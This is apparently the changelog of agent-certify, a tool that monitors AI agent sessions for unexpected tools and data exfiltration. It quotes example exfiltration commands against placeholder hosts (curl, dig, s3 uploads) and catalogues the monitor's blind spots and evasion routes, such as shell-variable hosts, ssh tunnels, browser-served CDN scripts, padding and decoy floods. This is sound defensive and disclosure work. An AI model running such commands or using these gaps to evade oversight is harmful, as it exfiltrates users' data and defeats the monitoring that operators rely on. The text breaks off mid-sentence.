# Changelog

All notable changes to agent-certify are documented here.
The format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/), and the
project uses [Semantic Versioning](https://semver.org/).

## [Unreleased]

## [0.8.1] - 2026-12-08

### Highlights

- **Two sources of detection noise removed**: an unseen tool on an MCP server
  the baseline already knows is a warning rather than a critical, and
  `node_count` no longer reports a difference of one node.
- **Indirect egress is declared and measured, not fixed**: an agent that writes
  a file naming a destination and then has a program serve or open it reaches
  somewhere agent-certify attributes to nothing. New benchmark blind spot
  `served_artifact_egress`; the correction is provenance, in v0.9.0.
- **Benchmark**: detection 100.0% (108/108) among covered types; 81.8%
  (108/132) of all injected faults, the four blind spots included — four points
  below 0.8.0 on the same 108 detections, which is what declaring a gap costs.

### Changed

- **`new_tool` is a warning, not critical, for an unseen tool on an MCP server
  the baseline already knows.** A server is one entry in an MCP client's
  configuration and its tools are discovered at run time, so a session that
  opens a page with `preview_navigate` where the baseline only saw
  `preview_open` has reached for a neighbouring verb of a server it already
  uses. The message names the server and how many of its tools were known:
  `New tool preview_navigate on known MCP server preview, which had 6 known
  tools`. Grouping is on the `mcp__<server>__<tool>` name every parser records,
  so it needs nothing from the server itself.
  - a tool whose **server** the baseline has never seen stays critical — that is
    a new capability, not a new verb;
  - a **rejected** tool stays critical in every case;
  - the thin-baseline rule (`--min-baseline-sessions`) still applies on its own,
    and the two reasons appear together in the detail when both hold.
- **`node_count` has an absolute floor of 2 nodes** (`NODE_COUNT_MIN_DELTA`),
  like the two volume checks. A baseline that never varied has a deviation of
  zero, so any difference at all used to be reported, and one node is the
  difference a session makes by searching for a tool it did not end up using.
  Node counts of 10, 11 and 12 against a baseline of 10 produced three `info`
  alerts saying the system was "larger than usual". Behaviour past two nodes is
  unchanged, sigma rules included.

### Added

- **`inject_served_artifact_egress`**, a fourth measured blind spot in the
  injection benchmark. Three calls, each read correctly, and a destination
  attributed to nothing: a `Write` of `index.html` holding
  `<script src="https://cdn.unknown.example.net/lib.js">`, a `Bash` call
  starting `python3 -m http.server 8000` over it, and a navigation to
  `http://localhost:8000/`. The CDN is in a content key, which is skipped on
  purpose and for a measured reason (`CONTENT_KEYS`; the `written_url`
  false-positive case is the other half of that rule), and the program that does
  fetch it is a browser, which writes no tool call. `localhost` is accepted in
  the injection's own baseline so the only unaccounted destination is the CDN's.
  Declared in `BLIND_SPOTS`, the row reads `not covered by any check`, and it
  becomes a `new_domain` detection by itself once v0.9.0 relates a written
  artifact to the program that serves it.
- `AnomalyInjector.know_tool()`, which makes a tool, its link and its node
  unremarkable in an injection's own baseline — the isolation `accept_domain()`
  already gave the decoy flood.
- `agent_certify.anomaly.mcp_tool_parts()`, which splits
  `mcp__<server>__<tool>` into its pair and returns None for anything that is
  not one.

### Documentation

- `README.md`, "Where this stops": a fourth boundary. agent-certify sees the
  destinations reached by the agent's own tool calls, not those reached by a
  program it launched — a browser opening a page the agent wrote. Measured in
  the benchmark, corrected in v0.9.
- `README.md`: the MCP server section and the anomaly table carry the new
  `new_tool` severity, and the `node_count` row carries its floor.
- `SECURITY.md` §6: the same limit, stated where the document describes what is
  read, beside the content-key rule it follows from.
- `README.md`: the benchmark table regenerated from a `scripts/benchmark.py`
  run, both rates side by side as ever.
- `ROADMAP.md`: v0.9.0 "Provenance" (AgentDojo, provenance, indirect egress,
  Codex and Pi parsers, `new_program` — OWASP ASI05, `mcp_manifest_changed` —
  OWASP ASI04, `missing_tool`, call volume per session length) and v0.10.0
  "Trust & telemetry" (revocation, destination fingerprints, hash-pinned lock
  file, cooperative cancellation, REG-001/002, OTel GenAI and OpenInference
  input, AutoGen parser, and a hashed new-counterparty study — OWASP ASI02).
  Each version lists the ASI identifier of every item taken from the OWASP Top
  10 for Agentic Applications.

### Upgrading from 0.8.0

No format changed, no API was removed and no certificate is affected. One thing
to know if you gate CI on this tool:

- **A CI run with `--fail-on critical` no longer stops on either of two
  findings**: an unseen tool on an MCP server the baseline already knows (now a
  warning), and a `node_count` difference of one node (now not reported at all).
  Both still appear in the report where they are reported at all, so nothing
  becomes invisible — but a pipeline that was failing on them will now pass.
  `--fail-on warning` restores a stop on the first; there is no option that
  restores the `node_count` floor, because a floor that can be turned off is a
  threshold and this one is not configurable on purpose.
- Everything else keeps its severity, including a **rejected** tool, which is
  critical whatever its server, and an unknown tool on a server the baseline has
  never seen.

### Provenance of the findings

The two noise cases and the blind spot were found by scanning the public
**One-Shot 3D Bench agent traces** — [`cfahlgren1/oneshot-3d-bench-traces`](https://huggingface.co/datasets/cfahlgren1/oneshot-3d-bench-traces)
by cfahlgren1, licensed **CC BY 4.0** — in which 14 models build a 3D model in
one shot across three harnesses. Sessions of one harness reached for
neighbouring verbs of a preview MCP server the baseline already knew, varied by
a node either way, and loaded a library from a CDN written into an `index.html`
that a local HTTP server then handed to a browser. None of those traces is used
in the test suite: every test and every injection here is synthetic, and no
model is named in the code, the tests or the benchmark.

## [0.8.0] - 2026-11-24

### Highlights

- **Destinations are read from shell command lines** — `curl`, `wget`, `scp`,
  `ssh`, `nc`, 23 clients in all, including object storage (`aws s3 cp`), DNS
  queries (`dig`), numeric address spellings (`http://2130706433/`) and
  internationalised names (`collector.xn--p1ai`).
- **Outbound volume per destination**, learned in the baseline and compared
  (`egress_volume_spike`), with an absolute floor under both volume checks.
- **No scan limit drops a host in silence**: reaching one is reported
  (`destination_scan_truncated`), critical when that call did name a
  destination.
- **Region policy, decided offline** (`forbidden_region`): country-code
  domains, internationalised ccTLDs included, or an address literal in a local
  DB-IP-format database. No name is resolved unless `--resolve-dns` says so,
  and never from the MCP server.
- **Certificates carry a signed `egress` section** (`cert_format` 3) — the
  patterns accepted and rejected, the forbidden regions, the destinations
  observed. Formats 1 and 2 keep their signed bytes and still verify.
- **An independent audit of this release is closed**, every finding listed by
  identifier below, including five classes of egress false negative that
  produced no destination, no truncation and no warning.
- **Benchmark**: detection 100.0% (108/108) among covered types; 85.7%
  (108/126) of all injected faults, blind spots included; 0 false positives
  (0/6 clean sessions).

### Upgrading from 0.7

Behaviour that changed by default. Everything here is a decision a script or a
CI gate can see.

- **`verify` exits 3, not 0, when egress coverage cannot be verified.** This
  includes **every certificate issued before 0.8** checked against a session
  that reached a destination: such a certificate has no `egress` section, so
  whether those destinations were certified is unanswerable. Re-issue the
  certificate with 0.8, or pass `--accept-unverified-egress` to accept the
  narrower check as valid (exit 0, warning on stderr). Exits 0, 1 and 2 keep
  their meaning.
- **A certificate with no validity window fails** (`cert_format` 1, issued
  before v0.5), unless `--allow-no-expiry`, which warns.
- **`certify` refuses to sign a system that already breaks its own egress
  rules** — a destination matching a rejected pattern, or one in a forbidden
  region — and exits 1 writing nothing. `--allow-egress-violations` signs
  anyway, records the violations in the signed section, and such a certificate
  then fails verification.
- **`certify` writes `cert_format` 3**, which a 0.7.x `verify` rejects. 0.8
  reads all three formats; an older verifier does not read this one. Upgrade
  the verifying side first.
- **`new_tool` is a warning, not critical, on a baseline of fewer than 5
  sessions** (`--min-baseline-sessions`, `0` restores the old behaviour). A
  *rejected* tool stays critical whatever the baseline.
- **Shell command lines are now read, so new destinations appear**: a host
  behind `curl` reaches the baseline and fires `new_domain` (critical) where
  0.7 saw nothing. Two anomaly categories are new and can reach `--fail-on`:
  `egress_volume_spike` and `destination_scan_truncated`.
- **The two volume checks are quieter**: a rise is reported only when it passes
  the baseline's maximum by at least `--min-call-delta` (10 calls) or
  `--min-egress-delta` (10 KiB); `0` turns a floor off. Reading a bare string
  as a destination is stricter too (host shape, and nothing from a value a
  `Write` call puts in a file). On eleven held-out real sessions the two
  together moved 109 anomalies to 72, and 94 criticals to 58, with every true
  alert surviving.
- **`watch` honours `--geoip-db` and `--resolve-dns`**, which it previously
  accepted and ignored.
- **Dependency floors**: `numpy>=1.26.4` (was 1.24.0) and
  `cryptography>=46.0.0` (was 41.0.0), both installed exactly and tested by the
  `lowest` CI job under Python 3.10. `requires-python` is unchanged at `>=3.10`.

### Audit 2026-11-24

A static audit of v0.8.0-to-be, read against this file, `README.md` and
`SECURITY.md`. The findings are listed by identifier because several were not
bugs in the code but **claims the documents made that the code did not keep** —
and an undeclared gap is worse than a declared one.

**Closed in `fix/egress-coverage`** (egress extraction, merged before this):

| id | finding |
|---|---|
| EGR-001 | an internationalised domain was read as "not a host": `https://collector.xn--p1ai/x` reached nobody |
| EGR-002 | only six URL schemes, and no cloud, resolver or database clients: `aws s3 cp f s3://bucket/k` and `dig secret.evil.example.net` named nothing |
| EGR-003 | an address written as an integer, in hex or in octal was not an address: `http://2130706433/x` |
| EGR-004 | the filename-label list was unpinned — a label that becomes a gTLD turns it into an egress hole, silently |
| EGR-005 | a command substituted into an assignment went unread with the assignment: `X=$(curl host/x)` |
| INT-002 | the benchmark quoted a detection rate that left declared blind spots out of the denominator |

**Closed here:**

| id | finding |
|---|---|
| INT-001 | `__version__` said 0.7.0 while the tree wrote `cert_format` 3, which no 0.7.0 can read. Now `0.8.0` (`0.8.0.dev0` until this release commit), with `MIN_VERSION_FOR_FORMAT` tying each format to the oldest version allowed to write it, and a test that fails if a format is added without its version |
| CRY-001 | `verify` exited 0 for a certificate that could not be checked against the session's destinations. It now exits **3** — "signature and topology valid, egress coverage not verifiable" — and `--accept-unverified-egress` returns that case to 0 explicitly |
| CRY-003 | a certificate with no validity window (format 1) verified as valid. With no expiry and no revocation, that is a credential nothing can retire: it now fails unless `--allow-no-expiry` is given |
| CRY-002 | the absence of revocation was a half-sentence. `SECURITY.md` §2 now states it as a property of the trust model, with the procedure that exists today (destroy the key, re-issue, shorten `--validity-days` for a certificate that leaves the organisation). The revocation file goes to v0.9 |
| MCP-001 | a timed-out MCP request abandons its thread — Python cannot kill one — so a retrying client piled threads up and made every later call slower. The server now refuses past `MAX_INFLIGHT` (2) with `server busy: N earlier request(s) still running`, and logs how many it has abandoned |
| PRV-001 | the project name (a filesystem path, so it can carry a user or client name) and the session id were exported in four places and named in neither document. Both are now named in `SECURITY.md` §5 and §6 and in the README, and `scan`/`watch --hash-project` replaces the project name with `sha256:<12 hex>` in the report, the JSON, the OTel span and the HTML |
| CFG-001 | CI tested three Python versions and the package claimed support for three; the matrix is now 3.10 – 3.14 |
| CFG-002 | the classifiers did not list 3.13 or 3.14 |
| SCA-002 | the dependency floors were asserted and never installed by anything. They are now **tested** floors: `numpy>=1.26.4` and `cryptography>=46.0.0`, installed exactly by a new `lowest` CI job under Python 3.10 which runs the whole suite and `pip-audit` against them. Set low enough to install on a frozen corporate image, because an unconstrained install takes the newest release anyway and a floor that blocks the install protects nobody. Hash-pinned locking goes to v0.9 |
| DOC-001 | "Development Status :: 3 - Alpha" for a package with a signed certificate format, a benchmark and a security policy: now **4 - Beta** |
| LIC-001 | a region report used DB-IP data under CC BY 4.0 without crediting it. `scan`, `watch` and `verify` now print `IP geolocation by DB-IP.com, CC BY 4.0` on stderr whenever `--geoip-db` was read |

**Deferred to v0.9** (in `ROADMAP.md`): the revocation file (CRY-002), and
hash-pinned dependency locking (SCA-002). Raising the floors becomes a step of
each release, since they are set low on purpose and go stale by design.

### Added
- **Five classes of egress false negative closed** (`agent_certify.domains`).
  A static audit of the extractor found five ways to reach a destination that
  produced **no destination, no truncation and no warning** — the report was
  silent, and none of the five was declared in the README or in `SECURITY.md`:
  - **internationalised names.** A host shape may now end in a punycode tag,
    and a Unicode host (`collector.рф`) is converted with the standard
    library's `idna` codec — never raising, nothing resolved — before the shape
    test. The punycode form is what is recorded and compared, so one pattern
    covers both spellings; a pattern typed in Unicode converts the same way
  - **schemes beyond the web.** `s3`, `gs`, `azure`, `abfs(s)`, `wasb(s)`,
    `smb`, `ssh`, `sftp`, `scp`, `rsync`, `tftp`, `redis(s)`, `postgres(ql)`,
    `mysql`, `mongodb`, `mongodb+srv`, `amqp(s)`, `mqtt` and `ldap(s)` join
    `http(s)`, `ws(s)` and `ftp(s)` (`URL_SCHEMES`). A scheme glued to a
    preceding word is not one: `logs://x` names nothing
  - **buckets and configured remotes**, which are destinations with no host
    name in them: `s3://logs-eu/key` and `rclone copy f backup:dir` are
    recorded as `s3:logs-eu` and `rclone:backup` — a `<kind>:<name>` shape no
    host can take. Accept and reject patterns apply as to a host, with
    `s3:*` for every bucket of a kind and no `*.` wildcard, and the **region
    is always `unknown`**, resolved for by nothing
  - **numeric addresses.** `2130706433`, `0x7f000001`, `0177.0.0.1` and
    `127.1` are all 127.0.0.1 to every socket library; all four normalise to
    the dotted quad and count as one destination
  - **command substitutions.** `$(…)` and backticks are read as a command line
    one level deep and then removed from the line that held them, so both
    `X=$(curl host/x)` and `TOKEN=$(cat f) curl api.example.net/v1` read
    correctly
- **Twenty-three network clients** (`NETWORK_COMMANDS`), in three new families:
  object storage and cloud (`aws`, `gcloud`, `gsutil`, `az`, `azcopy`,
  `rclone`, `mc`, `s3cmd`, `kubectl`), resolvers (`dig`, `nslookup`, `host`,
  `drill`) and databases, caches and TLS (`psql`, `mysql`, `mysqldump`,
  `redis-cli`, `mongosh`, `mongo`, `mongodump`, `openssl s_client`), plus
  `tftp` and `smbclient`. For these the destination is read from a named option
  or a connection URL rather than from the shape of a positional argument, so
  `aws --version`, `kubectl get pods` and `psql -f file.sql` name nothing and
  produce nothing. **For a resolver the queried name is the destination**: DNS
  exfiltration opens no connection, and a reader looking for connections saw
  none
- **`NOT_HOSTS_CHECKED`**: the day the filename-label list was last checked
  against the DNS root zone, pinned by a test that fails if the list changes
  without the date changing. A label that quietly becomes a gTLD turns that
  filter into an egress hole, so it is re-checked at every new ICANN gTLD round
- **Internationalised ccTLDs name their country, offline**
  (`IDN_CCTLD_COUNTRY` in `agent_certify.regions`): all 61 delegated IDN
  ccTLDs with the IANA Root Zone Database's own `iso3166_code` for each —
  `xn--p1ai` → `RU`, both Chinese forms → `CN`, `xn--90ais` → `BY`,
  `xn--mgba3a4f16a` → `IR`, India's fourteen scripts, Taiwan's two — read from
  the database's machine-readable form, cited in the module, and pinned by a
  test to the day the table was last checked. The determination source is
  reported as **`ccTLD (IDN)`**. A `forbidden_region RU` rule now reaches
  `collector.xn--p1ai`; before, the region came back `unknown` and the rule
  written to stop that destination said nothing about it
- **`scan --hash-project` and `watch --hash-project`**: the project name,
  which is derived from a filesystem path and can carry a user or client name,
  is replaced by `sha256:<first 12 hex characters>` in every output — report,
  JSON, OTel span, HTML. Stable, so sessions of one project still group
  together; pseudonymisation rather than anonymisation, and documented as such
- **`verify --allow-no-expiry`** and **`verify --accept-unverified-egress`**:
  the two waivers the new refusals need, each explicit and each warning on
  stderr
- **Attribution for GeoIP data**: `scan`, `watch` and `verify` print
  `IP geolocation by DB-IP.com, CC BY 4.0` on stderr whenever `--geoip-db` was
  read, as CC BY 4.0 asks
- **Six benchmark injections** — `idn_domain`, `cloud_storage`, `dns_exfil`,
  `numeric_ipv4`, `assignment_substitution`, each building a real argument
  object and handing it to the production extractor, all expected as
  `new_domain`/critical; and `forbidden_region_idn`, the region fault under an
  internationalised ccTLD, expected as a `forbidden_region` policy violation.
  All six detected on every trial

### Changed
- **`verify` has a third exit code.** 0 valid, 1 invalid, 2 usage, **3 signature
  and topology valid but egress coverage not verifiable** — the certificate
  carries no observed destinations and the session reached some, so whether
  those were the certified ones cannot be decided. `--accept-unverified-egress`
  makes that case 0. Documented in the README and in `verify --help`
- **A certificate with no validity window fails** (`cert_format` 1, issued
  before v0.5): no expiry plus no revocation is a credential nothing can
  retire. `--allow-no-expiry` accepts one with a warning
- **`__version__` is `0.8.0`**, and `MIN_VERSION_FOR_FORMAT` ties each
  certificate format to the oldest version allowed to write it (`cert_format`
  3 requires 0.8.0). It was `0.8.0.dev0` from the audit fix until this release
  commit, because a tree that writes a format no release reads must not claim
  a released version
- **The dependency floors are tested, and deliberately low**:
  `numpy>=1.26.4` (the oldest release the suite passes on under Python 3.10)
  and `cryptography>=46.0.0` (the oldest series with the Ed25519 API and wheels
  for every interpreter in the matrix, ~14 months old). A new **`lowest` CI
  job** installs exactly those two versions under Python 3.10, runs the suite,
  and runs `pip-audit` on that resolution without failing the build. The
  reasoning is in `pyproject.toml` and in `SECURITY.md` §2: an unconstrained
  install takes the newest release, so a high floor blocks frozen deployments
  without protecting anyone, while a frozen deployment has to follow
  `cryptography`'s advisories itself
- **CI matrix 3.10 – 3.14**, classifiers to match, and
  `Development Status :: 4 - Beta`
- **The MCP server refuses a tool call past two in flight** rather than piling
  up threads it cannot cancel, and reports how many it has abandoned
- **The benchmark reports two detection rates, always together**: the rate
  among the fault types a check is meant to catch, and the rate over
  **everything injected with the blind spots in the denominator**
  (`overall_detection_rate` in `--format json`). A covered-only rate alone
  reads as "nothing gets past this" while a fault nobody catches is counted out
  of the denominator; a test fails if that line ever carries one figure alone
- **A truncated scan is reported when a nesting that could hold a destination
  is too deep to read**, and not when it demonstrably holds none: a
  substitution whose text has neither a URL nor the name of a known client was
  read far enough to establish there is nothing in it

- **Where a destination is** (`agent_certify.regions`): a destination gets an
  ISO 3166-1 alpha-2 country code, decided **offline**, and the answer says how
  it was reached — `cctld` (a country-code domain: `api.example.cn` → `CN`,
  `bbc.co.uk` → `GB`; the table is the 249 assigned codes plus the seven
  exceptions), `geoip` (an address literal looked up in a local CSV of
  `ip_start,ip_end,country` rows — DB-IP's *IP to Country Lite* format, CC BY
  4.0 — read with a binary search and no dependency), or `unknown`. **No
  database ships with the package and none is downloaded.** A `.com` hosted
  elsewhere is `unknown`, which is the honest limit and is documented as one: a
  ccTLD is a registration rather than a location
- **`--resolve-dns`** on `scan`, `learn` and `watch`: resolves destination
  names to addresses so the database can place them. **The one option in
  agent-certify that makes a network connection** — off by default, requires
  `--geoip-db`, prints what it will do and which resolver it will use before
  the first lookup, resolves each name at most once per run with a bounded wait
  and a cap on the number of lookups. **Never available from the MCP server**,
  which answers region questions from host names alone and opens no socket
- **`--geoip-db`** on `scan`, `learn`, `watch` and `verify`: a local address
  database. Offline, so `verify` can use it without becoming a network tool
- **Policy rule `forbidden_region`** (target: `"CN,RU,BY,IR"` — an *example*;
  no country is forbidden by default and no sanctions list ships here). The
  violation names the destination, the country and **how the country was
  determined**, since a ccTLD, an address database and a DNS lookup are not
  equally strong. `"unknown_region": "warning"` reports destinations whose
  country cannot be determined; the default ignores them. `suggest-policy`
  never drafts the rule: which countries an organisation will not send data to
  is a decision with legal weight that no baseline implies
- **A signed `egress` section in certificates** (`cert_format` 3): the
  destination patterns accepted and rejected, the forbidden regions in force,
  and the destinations observed, all signed. `certify` reads the baseline and
  policy to fill it; `verify` reports a destination the certificate does not
  cover and one in a forbidden region, resolving regions offline.
  **Formats 1 and 2 keep their original signed bytes**, so every certificate
  issued before this still verifies — tested for each format, and checked
  end to end against a certificate issued by the real v0.7.0 code.
  `graph_hash` is unchanged: a certificate's identity is still its topology
- **`certify` refuses to sign a system that already breaks its own egress
  rules**: a destination matching a rejected pattern in the baseline, or one in
  a forbidden region of the policy. It exits 1, names each destination and the
  rule it broke, and writes nothing — a certificate says a system was in a
  known good state, and signing over a live violation would say the opposite of
  the evidence. `--allow-egress-violations` signs anyway, warns on stderr, and
  records the violations in the signed `egress` section
  (`violations_at_issue`), so the evidence travels with the signature; `verify`
  reports them, and such a certificate still fails verification. Both rules are
  checked offline, `--geoip-db` included (`certify` never resolves a name),
  through the new `certificate.egress_violations()`
- **`certify --omit-observed-destinations`**: keeps the accepted and rejected
  patterns and the forbidden regions in the certificate and leaves out the list
  of destinations the session reached, for a certificate that will be shared
  outside the organisation — observed host names can describe internal
  infrastructure that the topology never revealed. The key is absent rather
  than empty (an empty list would claim the session reached nothing), the
  omission is inside the signed bytes, and `verify` then checks the rejected
  patterns and the forbidden regions only and says so in its report
- **One region resolver for a whole `watch`**: the resolver is held for the
  process, so its cache covers the failures too. A name whose lookup ran past
  the deadline stays `unknown` and is never retried on a later cycle, which
  leaves one abandoned thread rather than one per cycle, and the cap on
  resolutions is a budget for the run rather than for each cycle. `watch` also
  honours `--geoip-db` and `--resolve-dns`, which it previously ignored
- `AnomalyInjector.inject_forbidden_region()` and `.forbid_region()`, and the
  `forbidden_region` benchmark row: the first fault scored against the **policy
  engine** rather than a baseline. The runner now checks policies as well as
  anomalies (`BenchmarkRunner.check_policy`, `Injection.policy` /
  `.expected_rule`, `TypeResult.expected_rule`,
  `BenchmarkResult.policy_cases`) — **16 fault types, 72/72 detected**, with
  three measured blind spots and one false-positive case
- `tests/test_regions.py`, `tests/test_cert_egress.py`,
  `tests/test_cli_regions.py`: the ccTLD table, the database loader and its
  malformed rows, the resolver's cache, timeout and lookup cap, the policy
  rule, the certificate section and both legacy formats, every CLI path, and —
  in every test that involves DNS — a fake `socket.getaddrinfo`, with guards
  that **fail the test if anything resolves a name** when it should not

### Fixed
- **A command line of a million commands is bounded** (`MAX_SHELL_SEGMENTS`,
  10 000). 10 MB of `a;` with an unbalanced quote took about nine seconds to
  analyse, against the thirty an MCP call is allowed in total; it now takes
  0.1 s. The bound is on the *split* rather than on the list afterwards, and
  reaching it is published as `destination_scan_truncated` with the reason
  `segments`, like every other bound
- **A URL's host has to look like a host.** The shape test (one dot and a
  letters-only suffix, or an address literal, or `localhost`) applied to bare
  values only, so anything after `scheme://` became a destination:
  `https://a`, `http://api/x`, `http://r`, `https://h%d.example.net/` and a URL
  at the end of a markdown span were reported as the hosts `a`, `api`, `r`,
  `h%d.example.net` and `` x.example.com` ``. Trailing prose and markdown
  punctuation is stripped first, bracketed IPv6 literals are now matched by the
  URL pattern at all (`http://[::1]/`), and `localhost` counts
- **Writing a URL is not calling it.** Nothing is read from the value of a
  field that carries file or document content — `content`, `new_string`,
  `old_string`, `file_text`, `new_source`, `text`, `body`, `edits`, `patch`,
  `diff`, `replacement` (`CONTENT_KEYS` in `agent_certify/domains.py`) — under
  any tool. A `Write` whose contents mention `curl evil.example.net` reaches
  nobody; the `Bash` call that runs the file afterwards is read as before,
  since `command` is not a content key. `NETWORK_KEYS` and `SHELL_KEYS` keep
  their behaviour exactly
- **A separator inside quotes is not a command.** A command line is split on
  `|`, `||`, `&&`, `;` and `&` only *outside* single and double quotes, `\"`
  honoured inside double ones, so `git commit -m "fix; curl api.example.net"`,
  `echo "a; wget b.example.net"` and
  `python -c "import os; print('curl x.example.net')"` reach nobody. They were
  read as two commands, the second of which looked like a `curl` invocation —
  a *mention* of a command taken for one, and 27 of the 43 hosts this release
  stopped reading were that or a filename. A wrapper's quoted command keeps its
  meaning through the depth-1 recursion (`bash -c "cd /tmp; curl x.example.net"`
  still reaches `x.example.net`). **A line break always separates** and quoting
  is judged one line at a time, so a stray quote cannot move the segment
  boundaries of the lines around it — doing it globally found *more* spurious
  hosts than the plain split, measured — and **a line whose quoting does not
  balance falls back to the old split**, verbatim, because a malformed command
  line is the shape an exfiltration attempt would take. A no-separator fast
  path keeps the common case below the cost of the plain split
- **A thin baseline is reported as thin.** On a baseline of fewer than
  `MIN_BASELINE_SESSIONS` (5, overridable per detector and with
  `--min-baseline-sessions`), an *unknown* tool is a warning rather than a
  critical, and the message says what it rests on — `not in 6 known tools,
  learned from 2 sessions`. Two sessions that happened not to use `Read` do not
  make `Read` a critical finding. A **rejected** tool stays critical whatever
  the baseline: that is a decision, not a statistic
- Measured over eleven held-out real sessions (baselines of two to four
  sessions, so a worst case), before and after back to back on the same files:
  **109 anomalies before, 72 after; 94 critical before, 58 after** —
  `new_domain` 83 → 53, `egress_volume_spike` 8 → 1, `new_tool` 6 critical → 6
  warning. Of the 104 hosts read before, 43 stopped being read and **not one
  had been contacted**: traced key by key, 16 were not shaped like a host, 19
  appeared only in a file-writing argument, and 8 were a fragment of a quoted
  argument. Every true alert survived, the outbound-volume spike included. Two
  hosts are now read that were not before: a bracketed IPv6 literal, which the
  URL pattern did not match at all, and one whose trailing punctuation is now
  stripped

- `agent-certify learn` warns when it learns from fewer than
  `MIN_BASELINE_SESSIONS` sessions, and says what will be noisy: an unknown
  tool, and the two volume checks comparing against a deviation that is near
  zero or as wide as its own mean
- `agent_certify.domains.host_shape()`, the one notion of "shaped like a host",
  used by both the URL search and the bare-value rule
- `AnomalyDetector.min_baseline_sessions` and `.thin_baseline`;
  `SessionWatcher(min_baseline_sessions=...)`; `scan`/`watch
  --min-baseline-sessions`
- `AnomalyInjector.inject_written_url()` and the `written_url` benchmark row: a
  **false-positive case** rather than a fault — a clean `Write` whose contents
  name a host, measured to produce nothing. Blind spots and false-positive
  cases both expect silence for opposite reasons, so the table and
  `BenchmarkResult` score them apart (`FALSE_POSITIVE_CASES`,
  `injected_false_positives`, `TypeResult.false_positive`)
- **Outbound volume per destination** (`egress_volume_spike`): a baseline now
  learns how many *bytes* each destination receives — mean, deviation, maximum
  and the number of sessions behind them (`domain_egress_volume`) — and a
  session is compared against it. Warning past 3σ above the mean, critical past
  5σ, twice the mean standing in when the baseline never varied, increases only:
  `Outbound volume to api.internal.example: 2.1 MB (baseline: 5.6 KB ± 262 B, 395.2σ)`
  It is the only check that can see exfiltration through a channel that is
  entirely normal: the topology, the call counts and the host name are all
  unchanged, and only the size of what left is out of place
- `agent_certify.domains.measure_call()` and `CallEgress`: the destinations of
  one tool call and the bytes it sent to each — the UTF-8 size of its arguments
  (compact JSON, sorted keys, so the same call measures the same from any
  parser), counted once. The literal request bodies named on its command lines
  (`DATA_OPTIONS`: `curl -d`/`--data*`/`-F`/`--form`/`-T`,
  `wget --post-data`/`--body-data`, httpie's `key=value`) are reported
  separately as `data_bytes` — how much of the call was a declared payload —
  and are **not** added to the outbound size, being already part of the
  argument text that carried them. Numbers only: no payload, no argument text,
  nothing of the content is kept
- **An absolute floor on both volume checks** (`CALL_MIN_DELTA_CALLS` = 10
  calls, `EGRESS_MIN_DELTA_BYTES` = 10 KiB): a rise is reported only when it
  also passes the baseline's *maximum* by at least that much, the no-variation
  "twice the mean" fallback included. Three deviations above a mean of 402
  bytes is 981 bytes and twice a mean of one call is two calls; neither is a
  finding, and a check that reports them is one an operator learns to skip.
  Both are arguments of `AnomalyDetector`, of `SessionWatcher`, and of
  `agent-certify scan`/`watch` (`--min-call-delta`, `--min-egress-delta`);
  `0` turns a floor off. On eleven held-out real sessions this removed 5 of 11
  `call_volume_spike` reports and 1 of 9 `egress_volume_spike` reports, leaving
  every finding that named a rise of tens of kilobytes or dozens of calls
- `AgentGraph.egress_bytes`, `.egress_calls`, `.record_egress()` and
  `.egress_total()`; `Baseline.domain_egress_volume` and
  `volume("egress", host)`. The Claude Code, CrewAI, LangGraph and MCP-log
  parsers fill them where they already read destinations, counting one call once
  even when a log writes its start and its end as two records
- **`destination_scan_truncated`**: reaching a scan limit is now counted on the
  call and on the graph (`truncated_scans`, `truncated_network_scans`,
  `truncation_reasons`, like `skipped_records`) and reported — warning, critical
  when that call did name a destination. Until now a host that fell past a bound
  disappeared with no trace, which made the bound a one-line evasion
- `AnomalyInjector.inject_exfiltration()` (`egress_volume_spike`, warning or
  worse: 20× the usual data to a destination the baseline knows, changing no
  node, link or call count at all), `.inject_decoy_flood()`
  (`destination_scan_truncated`, critical: a host buried behind 220 approved
  decoys in one command) and `.inject_padding_evasion()` (`new_domain`,
  critical: a host behind 70 000 characters of padding), plus `.accept_domain()`
- `AnomalyInjector.inject_file_upload_exfil()` and the `file_upload_exfil`
  anomaly type: the benchmark's **third blind spot**, `curl -T dump.sql <known
  host>`. The destination and the call are read; the volume is not, because the
  log holds the file's name and never its size — a blind spot of the data
  rather than of the parser, so it is measured and declared instead of estimated
- `tests/test_egress_volume.py`: the measurement, the bounds, the baseline, the
  thresholds, every output (JSON, text, Markdown, HTML, OTel, MCP) and the
  negative twin of each positive case
- **Shell command egress**: the command line of a shell tool call is now read
  for network destinations, which closes the `shell_domain` blind spot v0.7.0
  shipped and measured. `{"command": "curl -sS collector.example.net/x"}` gives
  `collector.example.net`, so the most common exfiltration path in an agent
  session reaches the baseline and fires `new_domain`:
  `[CRITICAL] Network destination collector.example.net in tool call — not in baseline`
- `agent_certify.domains.domains_in_command()`, with `SHELL_KEYS` (the fields
  that carry a command: `command`, `cmd`, `script` and their variants) and
  `NETWORK_COMMANDS` (the programs whose arguments name a destination: `curl`,
  `wget`, `http`/`https`, `nc`, `ncat`, `netcat`, `socat`, `telnet`, `ssh`,
  `scp`, `sftp`, `rsync`, `ftp`, `git` for its remote subcommands only, and
  `Invoke-WebRequest`, `Invoke-RestMethod`, `iwr`, `irm`, `Test-NetConnection`).
  The line is split on `|`, `||`, `&&`, `;`, `&` and newlines, tokenised with
  `shlex`, and `sudo`, `env VAR=x`, `time`, `nohup`, `command`, `exec` and
  leading `VAR=value` assignments are skipped. A destination is a positional
  argument shaped like `host`, `host:port`, `host/path`, `user@host` or
  `user@host:path`, a URL, or the value of an option that names one (`-x`,
  `--proxy`, `--resolve`, `--connect-to`, `ssh -J`)
- a command **inside** a command is read one level deep (`MAX_SHELL_DEPTH`):
  the value of `bash -c`, `sh -c`, `zsh -c`, `dash -c`, `pwsh -Command`,
  `powershell -Command` and `cmd /c` (bundled short flags such as `bash -lc`
  included), and the remote command of `ssh host '<command>'`, which records
  both the host connected to and the host that command then reached. The inner
  program is judged by the same rule, so `bash -c "echo example.com"` gives
  nothing
- `extract_domains(payload, shell_key=...)`, the shell counterpart of
  `network_key`
- `AnomalyInjector.inject_wrapped_shell_domain()` and the
  `wrapped_shell_domain` anomaly type (`new_domain`, critical): a host inside
  the command a shell wrapper runs
- `AnomalyInjector.inject_shell_var_domain()`, `.inject_ssh_tunnel_domain()`
  and the `shell_var_domain` / `ssh_tunnel_domain` anomaly types: the
  benchmark's **two new blind spots**, a host a command builds in a shell
  variable (`h=<host>; curl -sS $h/health`) and a host at the far end of a
  forwarding (`ssh -L 8080:<host>:80 ops@<jump>`, where the jump host is
